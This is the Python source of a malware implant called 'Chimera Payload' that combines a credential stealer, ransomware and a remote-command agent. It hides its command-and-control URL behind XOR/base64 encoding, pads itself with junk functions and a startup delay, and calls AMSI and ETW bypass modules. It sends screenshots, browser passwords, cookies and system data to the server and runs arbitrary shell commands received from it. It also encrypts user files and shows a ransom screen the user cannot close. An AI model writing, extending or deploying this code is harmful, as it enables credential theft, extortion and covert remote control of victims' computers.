#!/usr/bin/env python3
# ~/Desktop/Chimera/PayloadBuilder/payload.py
"""
Chimera Payload – Full Stealer + Ransomware + Decrypt
"""
import os
import sys
import time
import json
import socket
import subprocess
import urllib.request
import urllib.error
import ctypes
import base64
import platform
import shutil
import threading
import random
from datetime import datetime
from pathlib import Path

# ========== JUNK FUNCTIONS ==========
def _junk_loop_alpha():
    x = 0
    for i in range(200):
        x ^= (i * 13 + 7) & 0xFF
        for j in range(30):
            x = (x + j) % 256
            if x > 200:
                x = 0
    return x

def _junk_string_beta():
    s = ""
    for i in range(40):
        s += chr(65 + (i * 5) % 26)
        if i % 3 == 0:
            s += chr(97 + i % 26)
    return s

def _junk_list_gamma():
    data = []
    for i in range(60):
        data.append(i * 7)
        if i % 4 == 0:
            data.pop() if data else None
        elif i % 7 == 0:
            data.insert(0, i * 3)
    return sum(data) if data else 0

def _junk_math_delta():
    a = 2.71828
    b = 3.14159
    for _ in range(30):
        a = (a * b) % 7
        b = (b + a) / 2.5
        if a > 4:
            a -= 1
        else:
            b += 0.3
    return a + b

def _junk_recursive_epsilon(n=12):
    if n <= 0:
        return 0
    return _junk_recursive_epsilon(n-1) + n * 3

def _junk_bytearray_zeta():
    ba = bytearray(b'abcdefghijklmnopqrstuvwxyz')
    for i in range(len(ba)):
        ba[i] = ba[i] ^ 0x33
        if i % 5 == 0:
            ba[i] += 2
    return bytes(ba)

def _junk_nested_eta():
    total = 0
    for i in range(40):
        for j in range(25):
            for k in range(15):
                total += (i * j * k) % 11
                if total > 5000:
                    total = 0
    return total

def _junk_json_theta():
    import json
    d = {"a": 1, "b": 2}
    for i in range(25):
        d[f"k{i}"] = i * 5
        if i % 6 == 0:
            d.popitem()
    return json.dumps(d)

_junk_loop_alpha()
_junk_string_beta()
_junk_list_gamma()
_junk_math_delta()
_junk_recursive_epsilon(10)
_junk_bytearray_zeta()
_junk_nested_eta()
_junk_json_theta()

# ========== STARTUP DELAY ==========
def _startup_delay():
    delay = random.randint(5, 15)
    time.sleep(delay)
    return delay
_startup_delay()

# ========== OBFUSCATION ENGINE ==========
class _StrObf:
    @staticmethod
    def xor_decrypt(enc_b64: str, key: int = 0x55) -> str:
        try:
            enc = base64.b64decode(enc_b64)
            dec = bytes([b ^ key for b in enc])
            return dec.decode('utf-8')
        except:
            return ""

# ========== OBFUSCATED CONFIG ==========
class _Cfg:
    C2_URL_ENC = "PSEhJW96emRle2V7Z3tnZW9tZW1l"           # http://10.0.2.20:8080
    API_REG_ENC = "ejQlPHonMDI8JiEwJw=="                 # /api/register
    API_COLL_ENC = "ejQlPHo2Ojk5MDYh"                   # /api/collect
    API_GET_ENC = "ejQlPHoyMCEKNjo4ODQ7MQ=="            # /api/get_command
    API_RES_ENC = "ejQlPHo2Ojg4NDsxCicwJiA5IQ=="        # /api/command_result
    API_DEC_ENC = "ejQlPHoxMDYnLCUhPDo7Cj4wLCY="        # /api/decryption_keys
    LOG_FILE = "chimera.log"
    TEMP_DIR = "C:\\Temp"

    @staticmethod
    def get(key_enc):
        return _StrObf.xor_decrypt(key_enc, 0x55)

C2_URL = _Cfg.get(_Cfg.C2_URL_ENC)
API_REGISTER = _Cfg.get(_Cfg.API_REG_ENC)
API_COLLECT = _Cfg.get(_Cfg.API_COLL_ENC)
API_GET_CMD = _Cfg.get(_Cfg.API_GET_ENC)
API_CMD_RES = _Cfg.get(_Cfg.API_RES_ENC)
API_DECRYPT_KEYS = _Cfg.get(_Cfg.API_DEC_ENC)

# ========== GLOBALS ==========
_ransom_engine = None
LOG_FILE = None
DESKTOP = os.path.join(os.environ.get('USERPROFILE', ''), 'Desktop')
TEMP = os.environ.get('TEMP', os.getcwd())
_overlay_root = None
_overlay_thread = None

# ========== LOGGING ==========
def _log(msg):
    global LOG_FILE
    if LOG_FILE is None:
        try:
            log_path = os.path.join(TEMP, _Cfg.LOG_FILE)
            os.makedirs(TEMP, exist_ok=True)
            with open(log_path, 'a') as f:
                pass
            LOG_FILE = log_path
        except:
            LOG_FILE = os.path.join(DESKTOP, _Cfg.LOG_FILE)
    try:
        with open(LOG_FILE, 'a') as f:
            f.write(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
    except:
        pass

def _early_log(msg):
    try:
        temp_log = os.path.join(TEMP, 'chimera_startup.log')
        with open(temp_log, 'a') as f:
            f.write(f"[{datetime.now()}] {msg}\n")
    except:
        pass
    try:
        desktop_log = os.path.join(DESKTOP, 'chimera_startup.log')
        with open(desktop_log, 'a') as f:
            f.write(f"[{datetime.now()}] {msg}\n")
    except:
        pass

_early_log("=== PAYLOAD STARTED ===")

# ========== FULL‑SCREEN OVERLAY (No Image) ==========
def close_overlay():
    global _overlay_root
    if _overlay_root:
        try:
            _overlay_root.destroy()
            _overlay_root = None
            return True
        except:
            return False
    return False

def _show_ransom_overlay(files_encrypted):
    global _overlay_root, _overlay_thread
    try:
        import tkinter as tk
        def create():
            global _overlay_root
            root = tk.Tk()
            _overlay_root = root
            root.attributes('-fullscreen', True, '-topmost', True)
            root.configure(bg='black')
            # Disable close button and Escape key
            root.protocol("WM_DELETE_WINDOW", lambda: None)
            root.bind('<Escape>', lambda e: None)
            # Create text
            msg = f"RAMA\n\nYOUR FILES HAVE BEEN ENCRYPTED\n\nFiles affected: {files_encrypted}\n\nContact us for decryption instructions."
            label = tk.Label(root, text=msg, fg='red', bg='black', font=('Arial', 32, 'bold'), justify='center')
            label.place(relx=0.5, rely=0.5, anchor='center')
            root.mainloop()
        _overlay_thread = threading.Thread(target=create, daemon=True)
        _overlay_thread.start()
        return True
    except Exception as e:
        _log(f"Overlay error: {e}")
        # Fallback: message box
        ctypes.windll.user32.MessageBoxW(0, f"Your files have been encrypted!\n\nFiles affected: {files_encrypted}", "Ransomware", 0x10 | 0x1)
        return False

def display_ransom_note(files_encrypted):
    _show_ransom_overlay(files_encrypted)

# ========== RANSOMWARE HELPERS ==========
def start_full_ransomware():
    global _ransom_engine
    try:
        def send_keys_cb(data):
            data['victim_id'] = get_victim_id()
            send_to_c2(API_COLLECT, data)
        from modules.ransomware import RansomwareEngine
        _ransom_engine = RansomwareEngine(send_key_callback=send_keys_cb)
        keys = _ransom_engine.generate_keys()
        if not keys:
            return "Ransomware failed: key generation error"
        result = _ransom_engine.encrypt_full_system()
        files_enc = result.get('files_encrypted', 0)
        display_ransom_note(files_enc)
        return f"Ransomware executed. Files encrypted: {files_enc}"
    except Exception as e:
        return f"Ransomware error: {e}"

# ========== FULL DECRYPTION ==========
def decrypt_full_system():
    close_overlay()   # close the ransom overlay
    _log("Decryption started.")
    vid = get_victim_id()
    try:
        req_url = f"{C2_URL}{API_DECRYPT_KEYS}/{vid}"
        _log(f"Fetching keys from: {req_url}")
        req = urllib.request.Request(req_url)
        response = urllib.request.urlopen(req, timeout=30)
        data = json.loads(response.read().decode())
        if not data.get('exists'):
            _log("No decryption keys found on server.")
            return "Decryption failed: No keys found on server."
        private_key_b64 = data['private_key']
        hmac_keys = data['hmac_keys']
        if not private_key_b64:
            _log("Private key missing.")
            return "Decryption failed: Private key missing."
        private_key_bytes = base64.b64decode(private_key_b64)
        _log(f"Received private key ({len(private_key_bytes)} bytes) and {len(hmac_keys)} HMAC keys.")
    except Exception as e:
        _log(f"Failed to fetch keys: {e}")
        return f"Decryption error: {e}"

    # Build a normalized dictionary: resolve any symlinks/junction points
    norm_hmac = {}
    for k, v in hmac_keys.items():
        try:
            # Resolve to real path (follows junction points)
            real_k = os.path.realpath(k)
            norm_hmac[real_k] = v
            # Also store the original path as fallback
            norm_hmac[k] = v
        except:
            norm_hmac[k] = v

    decrypted_count = 0
    failed_count = 0
    failed_files = []

    # Only scan user directories to reduce time
    user_profile = os.environ.get('USERPROFILE', '')
    target_dirs = [
        os.path.expanduser("~"),
        os.path.join(user_profile, 'Desktop'),
        os.path.join(user_profile, 'Documents'),
        os.path.join(user_profile, 'Downloads'),
        os.path.join(user_profile, 'Pictures'),
        os.path.join(user_profile, 'Music'),
        os.path.join(user_profile, 'Videos'),
    ]
    target_dirs = [d for d in set(target_dirs) if os.path.exists(d)]
    _log(f"Scanning directories: {target_dirs}")

    for base_dir in target_dirs:
        _log(f"Scanning {base_dir}")
        for root, dirs, files in os.walk(base_dir):
            for file in files:
                if file.endswith('.encrypted'):
                    full_path = os.path.join(root, file)
                    # Try multiple path variants
                    hmac_key_b64 = None
                    # 1. Exact path
                    if full_path in norm_hmac:
                        hmac_key_b64 = norm_hmac[full_path]
                    # 2. Real path (resolved)
                    if not hmac_key_b64:
                        real_path = os.path.realpath(full_path)
                        if real_path in norm_hmac:
                            hmac_key_b64 = norm_hmac[real_path]
                    # 3. Normalized path
                    if not hmac_key_b64:
                        norm_path = os.path.normpath(full_path)
                        if norm_path in norm_hmac:
                            hmac_key_b64 = norm_hmac[norm_path]
                    if hmac_key_b64:
                        _log(f"Found HMAC key for: {full_path}")
                        try:
                            hmac_key_bytes = base64.b64decode(hmac_key_b64)
                            from modules.ransomware import RansomwareEngine
                            RansomwareEngine.safe_decrypt_file(
                                full_path,
                                private_key_bytes,
                                hmac_key_bytes,
                                log_callback=_log
                            )
                            decrypted_count += 1
                            _log(f"✅ Decrypted: {full_path}")
                        except Exception as e:
                            _log(f"❌ Failed to decrypt {full_path}: {e}")
                            failed_count += 1
                            failed_files.append(full_path)
                    else:
                        _log(f"⚠️ No HMAC key for: {full_path}")
                        # Log a few sample keys for debugging
                        if failed_count < 5:
                            _log(f"  Sample HMAC keys: {list(norm_hmac.keys())[:3]}")
                        failed_count += 1
                        failed_files.append(full_path)

    result_msg = f"Decryption finished. Success: {decrypted_count}, Failed: {failed_count}"
    if failed_files:
        result_msg += f"\nFailed files: {', '.join(failed_files[:10])}"
    _log(result_msg)
    return result_msg
    
# ========== COMMAND EXECUTION ==========
def encrypt_single_file(path):
    global _ransom_engine
    if not _ransom_engine:
        from modules.ransomware import RansomwareEngine
        def send_keys_cb(data):
            data['victim_id'] = get_victim_id()
            send_to_c2(API_COLLECT, data)
        _ransom_engine = RansomwareEngine(send_key_callback=send_keys_cb)
        if not _ransom_engine.generate_keys():
            return "Key generation failed"
    result = _ransom_engine.encrypt_specific_file(path)
    return json.dumps(result)

def encrypt_directory(path):
    global _ransom_engine
    if not _ransom_engine:
        from modules.ransomware import RansomwareEngine
        def send_keys_cb(data):
            data['victim_id'] = get_victim_id()
            send_to_c2(API_COLLECT, data)
        _ransom_engine = RansomwareEngine(send_key_callback=send_keys_cb)
        if not _ransom_engine.generate_keys():
            return "Key generation failed"
    result = _ransom_engine.encrypt_directory(path)
    return json.dumps(result)

def execute_command(command):
    _log(f"Executing command: {command}")
    try:
        if command == "START_RANSOMWARE":
            return start_full_ransomware()
        elif command == "START_DECRYPT":
            return decrypt_full_system()
        elif command.startswith("RANSOM_FILE|"):
            parts = command.split("|", 1)
            if len(parts) >= 2:
                return encrypt_single_file(parts[1])
            return "Invalid format: RANSOM_FILE|path"
        elif command.startswith("RANSOM_DIR|"):
            parts = command.split("|", 1)
            if len(parts) >= 2:
                return encrypt_directory(parts[1])
            return "Invalid format: RANSOM_DIR|path"
        elif command.startswith("GET_LOG"):
            return fetch_decryption_log()
        else:
            result = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True,
                timeout=30,
                creationflags=subprocess.CREATE_NO_WINDOW
            )
            return result.stdout if result.stdout else result.stderr
    except Exception as e:
        import traceback
        error_msg = f"Command execution error: {str(e)}\n{traceback.format_exc()}"
        _log(error_msg)
        return error_msg

# ========== CORE HELPERS ==========
def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

def get_mac():
    try:
        import uuid
        mac = uuid.getnode()
        return ':'.join(('%012X' % mac)[i:i+2] for i in range(0, 12, 2))
    except:
        return "00-00-00-00-00-00"

def get_victim_id():
    hostname = socket.gethostname()
    ip = get_local_ip()
    mac = get_mac()
    return f"{hostname}_{mac.replace(':', '')}_{ip.replace('.', '_')}"

def send_to_c2(endpoint, data):
    url = f"{C2_URL}{endpoint}"
    _log(f"send_to_c2: URL={url}")
    try:
        req = urllib.request.Request(
            url,
            data=json.dumps(data, default=str).encode('utf-8'),
            headers={'Content-Type': 'application/json'}
        )
        response = urllib.request.urlopen(req, timeout=15)
        _log(f"send_to_c2 success: status={response.getcode()}")
        return True
    except Exception as e:
        _log(f"send_to_c2 error: {e}")
        return False

def get_system_info():
    info = {
        "hostname": socket.gethostname(),
        "ip": get_local_ip(),
        "mac": get_mac(),
        "os": platform.system(),
        "os_version": platform.version(),
        "architecture": platform.machine(),
        "cpu": platform.processor(),
        "username": os.getlogin() if hasattr(os, 'getlogin') else "Unknown",
        "domain": os.environ.get('USERDOMAIN', 'Unknown')
    }
    try:
        import psutil
        info["memory"] = f"{round(psutil.virtual_memory().total / (1024**3), 2)} GB"
        info["cpu_cores"] = psutil.cpu_count()
        info["cpu_usage"] = psutil.cpu_percent(interval=0.5)
        disks = []
        for part in psutil.disk_partitions():
            try:
                usage = psutil.disk_usage(part.mountpoint)
                disks.append({
                    "mount": part.mountpoint,
                    "total": f"{round(usage.total / (1024**3), 2)} GB",
                    "used": f"{round(usage.used / (1024**3), 2)} GB",
                    "free": f"{round(usage.free / (1024**3), 2)} GB"
                })
            except:
                pass
        info["disks"] = disks
    except:
        pass
    return info

def capture_screenshot():
    try:
        from PIL import ImageGrab
        import io
        _log("Capturing screenshot...")
        screenshot = ImageGrab.grab(all_screens=True)
        buffered = io.BytesIO()
        screenshot.save(buffered, format="PNG")
        img_base64 = base64.b64encode(buffered.getvalue()).decode('utf-8')
        _log(f"Screenshot captured: {len(buffered.getvalue())} bytes")
        return img_base64
    except Exception as e:
        _log(f"Screenshot error: {e}")
        return None

def send_system_info():
    info = get_system_info()
    data = {"victim_id": get_victim_id(), "type": "system_info", "content": info}
    _log("Sending system_info...")
    return send_to_c2(API_COLLECT, data)

def send_screenshot():
    img = capture_screenshot()
    if not img:
        return False
    data = {
        "victim_id": get_victim_id(),
        "type": "screenshot",
        "content": {"image": img, "size": len(img), "timestamp": datetime.now().isoformat()}
    }
    _log("Sending screenshot...")
    return send_to_c2(API_COLLECT, data)

def send_browser_data():
    try:
        from modules.credential_collector import CredentialCollector
        creds = CredentialCollector.collect()
        browsers = creds.get('browsers', [])
        combined = {"passwords": [], "cookies": [], "history": [], "autofill": []}
        for browser in browsers:
            combined["passwords"].extend(browser.get("passwords", []))
            combined["cookies"].extend(browser.get("cookies", []))
            combined["history"].extend(browser.get("history", []))
            combined["autofill"].extend(browser.get("autofill", []))
        _log(f"Combined browser data - History: {len(combined['history'])}, Passwords: {len(combined['passwords'])}, Cookies: {len(combined['cookies'])}")
        data = {"victim_id": get_victim_id(), "type": "browser_data", "content": combined}
        _log("Sending browser_data...")
        return send_to_c2(API_COLLECT, data)
    except Exception as e:
        _log(f"Error in send_browser_data: {e}")
        return False

def get_commands():
    try:
        data = {"victim_id": get_victim_id()}
        req = urllib.request.Request(
            f"{C2_URL}{API_GET_CMD}",
            data=json.dumps(data).encode('utf-8'),
            headers={'Content-Type': 'application/json'}
        )
        response = urllib.request.urlopen(req, timeout=10)
        result = json.loads(response.read().decode())
        if result.get('has_command'):
            command = result.get('command')
            command_id = result.get('command_id')
            _log(f"Got command: {command}")
            output = execute_command(command)
            result_data = {"victim_id": get_victim_id(), "command_id": command_id, "result": output}
            send_to_c2(API_CMD_RES, result_data)
            return True
        return False
    except Exception as e:
        _log(f"Get commands error: {e}")
        return False

def send_surveillance_data(data):
    send_to_c2(API_COLLECT, data)

def send_enhanced_data():
    vid = get_victim_id()
    from modules.system_collector import SystemCollector
    from modules.credential_collector import CredentialCollector
    from modules.user_data_collector import UserDataCollector
    sys_info = SystemCollector.collect()
    send_to_c2(API_COLLECT, {"victim_id": vid, "type": "system_network", "content": sys_info})
    creds = CredentialCollector.collect()
    send_to_c2(API_COLLECT, {"victim_id": vid, "type": "credentials", "content": creds})
    user_data = UserDataCollector.collect()
    send_to_c2(API_COLLECT, {"victim_id": vid, "type": "user_data", "content": user_data})
    _log("Enhanced data sent.")

def register():
    info = get_system_info()
    data = {
        "victim_id": get_victim_id(),
        "hostname": info["hostname"],
        "ip": info["ip"],
        "mac": info["mac"],
        "os": info["os"],
        "os_version": info["os_version"],
        "architecture": info["architecture"],
        "cpu": info.get("cpu", "Unknown"),
        "memory": info.get("memory", "Unknown"),
        "disk": json.dumps(info.get("disks", [])),
        "username": info.get("username", "Unknown"),
        "domain": info.get("domain", "Unknown")
    }
    _log("Attempting to register...")
    return send_to_c2(API_REGISTER, data)

# ========== AMSI BYPASS ==========
def patch_amsi():
    try:
        from modules.amsi_bypass import AMSIBypass
        if AMSIBypass.patch_amsi_registry():
            return True
        if AMSIBypass.patch_amsi_com():
            return True
        return False
    except Exception as e:
        _log(f"AMSI bypass error: {e}")
        return False

def patch_etw():
    try:
        from modules.amsi_bypass import AMSIBypass
        return AMSIBypass.patch_etw_registry()
    except Exception as e:
        _log(f"ETW bypass error: {e}")
        return False

# ========== MAIN LOOP ==========
def main():
    global LOG_FILE
    _log("="*60)
    _log("Chimera Payload – Obfuscated")
    _log(f"Victim ID: {get_victim_id()}")
    _log(f"Log File: {LOG_FILE}")
    _log("="*60)

    # Ensure temp directory exists
    try:
        os.makedirs(TEMP, exist_ok=True)
    except:
        pass

    # ---- AMSI & ETW BYPASS ----
    _log("Attempting AMSI bypass...")
    if patch_amsi():
        _log("✅ AMSI patched successfully")
    else:
        _log("⚠️ AMSI patch failed")
    if patch_etw():
        _log("✅ ETW patched successfully")
    else:
        _log("⚠️ ETW patch failed")

    # ---- Startup marker ----
    try:
        with open(os.path.join(DESKTOP, 'payload_started.txt'), 'w') as f:
            f.write(f"Payload started at {datetime.now()}\n")
    except:
        pass

    # ---- Initial Data Collection ----
    _log("Starting registration...")
    register()
    time.sleep(1)

    _log("Sending system_info...")
    send_system_info()
    time.sleep(1)

    _log("Sending screenshot...")
    send_screenshot()
    time.sleep(1)

    _log("Sending browser_data...")
    send_browser_data()
    time.sleep(1)

    _log("Sending enhanced_data...")
    send_enhanced_data()

    # ---- Start Surveillance ----
    try:
        from modules.surveillance import Surveillance
        surv = Surveillance(get_victim_id(), send_surveillance_data)
        surv.start()
    except Exception as e:
        _log(f"Surveillance start error: {e}")

    # ---- Main Loop ----
    counter = 0
    while True:
        try:
            if counter % 5 == 0:
                get_commands()
            if counter % 30 == 0:
                send_screenshot()
            if counter % 60 == 0:
                send_system_info()
                send_enhanced_data()
            if counter % 120 == 0:
                send_browser_data()
            time.sleep(1)
            counter += 1
        except Exception as e:
            import traceback
            _log(f"Loop error: {e}\n{traceback.format_exc()}")
            time.sleep(5)

if __name__ == "__main__":
    main()
